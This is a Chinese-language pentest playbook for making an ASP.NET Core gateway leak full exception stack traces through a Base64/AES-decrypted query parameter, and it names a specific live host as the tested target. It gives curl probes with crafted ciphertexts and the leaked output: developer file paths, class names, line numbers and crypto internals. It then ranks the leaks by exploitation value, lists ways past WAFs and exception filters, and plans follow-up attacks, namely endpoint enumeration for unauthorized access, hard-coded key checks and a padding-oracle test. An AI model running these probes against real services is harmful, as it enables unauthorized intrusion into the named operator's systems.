# .NET 网关 Base64/AES 参数未捕获异常 → 完整 StackTrace 回显

## 0. 前置条件
- 目标为 ASP.NET Core (.NET 6/7/8) 服务，存在把请求参数当 Base64 AES-CBC 密文解密的接口。
- 该接口匿名可达（无需 Cookie / Token / 签名）。
- 后端未启用统一异常过滤器（或异常对象被直接 ToString 塞进响应 Description）。

本例实测入口：`https://dcdgateway.keledge.com/transfer/dcd/net/content/stream?q=<base64>`

## 1. 判定参数是否被当作 Base64 解码
```bash
curl -sk -i 'https://<HOST>/transfer/dcd/net/content/stream?q=x'
```
命中回显：
```
HTTP/1.1 200 OK
{"Success":false,"Code":21,"Description":"发生异常错误，请稍后重试！，The input is not a valid Base-64 string ..."}
```
要点：HTTP 200 + 业务失败码，错误文案里出现 .NET `Convert.FromBase64String` 的原生异常文本 → q 直接进解码流程，且异常未被吞。

## 2. 触发 AES 解密异常，拿完整栈
传 16 字节（正好一个 AES block）但 padding 非法的密文：
```bash
curl -sk -i 'https://<HOST>/transfer/dcd/net/content/stream?q=AAAAAAAAAAAAAAAAAAAAAA%3D%3D'
```
回显（节选）：
```
{"Success":false,"Code":21,"Description":"发生异常错误，请稍后重试！，Padding is invalid and cannot be removed.
   at Internal.Cryptography.UniversalCryptoDecryptor.DepadBlock(ReadOnlySpan`1 block, Int32 padSize, Int32 blockSize)
   at Tiefeiying.Security.Aes.AesHandle(Byte[] valueBytes, Byte[] keyBytes, Boolean encrypt)
   at Tiefeiying.Security.Aes.Decrypt(String value, Byte[] key)
   at ZhishuAqr.WebApi.Controllers.ContentController.Stream() in E:\code\C#\dcd_apr\code\ZhishuAqr.WebApi\Controllers\ContentController.cs:line 1406
   at ZhishuAqr.WebApi.Middlewares.FileTranslateMiddleware.Invoke(HttpContext context) ..."}
```

## 3. 换长度做稳定性二次确认
```bash
curl -sk -i 'https://<HOST>/transfer/dcd/net/content/stream?q=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA%3D'
```
回显（节选）：
```
{"Success":false,"Code":21,"Description":"... The input data is not a complete block. ...
   at ZhishuAqr.WebApi.Controllers.ContentController.Stream() in E:\code\C#\dcd_apr\code\ZhishuAqr.WebApi\Controllers\ContentController.cs:line 1406 ..."}
```
不同密文长度触发不同 Crypto 异常，但回显同一源码路径与行号 → 栈回显稳定、可重复。

## 4. 判据
成立需同时满足：
1. HTTP 200（或 500），响应体为 JSON，且 `Description` / `message` 字段中出现原生 .NET 异常文本；
2. 出现 `at <Namespace>.<Class>.<Method>()` 调用帧；
3. 出现 `in <盘符或绝对路径>.cs:line <N>` 形式的源码坐标；
4. 至少两种不同输入复现同一路径（排除偶发）。

只回显固定文案（如“系统繁忙，请稍后重试”）→ 不成立，说明已被全局异常中间件接管。

## 5. 泄漏清单（按可利用价值排序）
| 泄露项 | 示例（已按本实例） | 用途 |
|---|---|---|
| 开发机绝对源码路径 | `E:\code\C#\dcd_apr\code\ZhishuAqr.WebApi\Controllers\ContentController.cs` | 反推仓库结构、定位源码/配置同目录文件、路径穿越落点 |
| Controller 类与方法 + 行号 | `ContentController.Stream() ... line 1406` | 精确到行的代码审计坐标（该行即解密调用点） |
| 内部加密库/命名空间 | `Tiefeiying.Security.Aes.Decrypt`、`AesHandle` | 说明密钥由服务端统一管理，判断是否存在硬编码 key/IV 与 ECB/CBC 模式 |
| 中间件链 | `ZhishuAqr.WebApi.Middlewares.FileTranslateMiddleware.Invoke` | 揭示内容流式转发链路，可据此找同链路上的其它接口 |
| 框架内部类 | `Internal.Cryptography.UniversalCryptoDecryptor.DepadBlock` | 反推 .NET 运行时版本区间（DepadBlock 为 .NET 6+ 内部实现） |

## 6. 失败常见原因 / 变体
- **统一异常过滤器**：Description 只剩业务文案 → 换同控制器其它 action、换 body 型参数、换 HTTP 方法（GET→POST JSON）再试。
- **WAF 拦截**：超长 `=` 串、`..`、`%` 编码被拦（403/404）→ 用 16/32/48/64 字节的纯 `A` 密文，避免特殊字符。
- **参数不在 query**：试 `POST /.../stream` + `Content-Type: application/json` + `{"q":"..."}`，或 form-urlencoded。
- **先 Padding 后长度**：若 16 字节没有栈，试 32 字节（两个 block，可能过长度校验后才 Padding 失败）。
- **返回 Success:true / Data 空**：说明参数不是密文入口，或该接口有前置校验（先看 Code 码表，21=异常、13=Nonce 重放等）。

## 7. 后续动作建议
1. 用泄露的 Controller 名横向枚举同代码基的 `/net/**` 接口，测未授权内容下发与路径拼接。
2. 以 `AesHandle/Decrypt` 为关键词判断是否存在固定 key（可对比同产品另一实例的栈，路径不同但类名相同 = 同代码基）。
3. 结合泄露行号定位解密分支，验证可控密文是否导致 Padding Oracle（这里异常文本可区分 Padding vs block length，具备 Oracle 特征）。

## 8. 实例记录
- 入口：`https://<HOST>/transfer/dcd/net/content/stream`
- 代码基：`ZhishuAqr.WebApi`（ASP.NET Core），解密库 `Tiefeiying.Security.Aes`
- 源码路径：`<DEV_DRIVE>:\code\C#\<PROJECT>\code\ZhishuAqr.WebApi\Controllers\ContentController.cs:line 1406`
- 同代码基另有独立实例（不同部署路径），类名一致 → 该栈回显缺陷属代码级，不是单机配置问题。